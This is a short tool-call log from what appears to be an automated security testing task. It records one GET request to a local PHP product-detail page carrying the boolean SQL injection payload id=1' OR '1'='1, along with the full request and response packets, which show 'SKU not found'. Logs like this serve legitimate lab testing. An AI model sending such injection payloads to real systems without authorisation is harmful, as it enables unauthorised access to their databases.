# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-5
- **Identifier**: detail_sqli_boolean_true
- **Call ID**: 3KuiwDjBvU6XdxIRBRBoYW5Tg52

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1' OR '1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (217 bytes):
GET /sku_product_detail.php?id=1%27+OR+%271%27%3D%271 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 188ns, connect: 202.647µs, server: 27.628787ms, total: 28.65963ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:217] saved to /home/djx/yakit-projects/temp/http-request-3534722988.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-1823783319.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 12:48:09 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
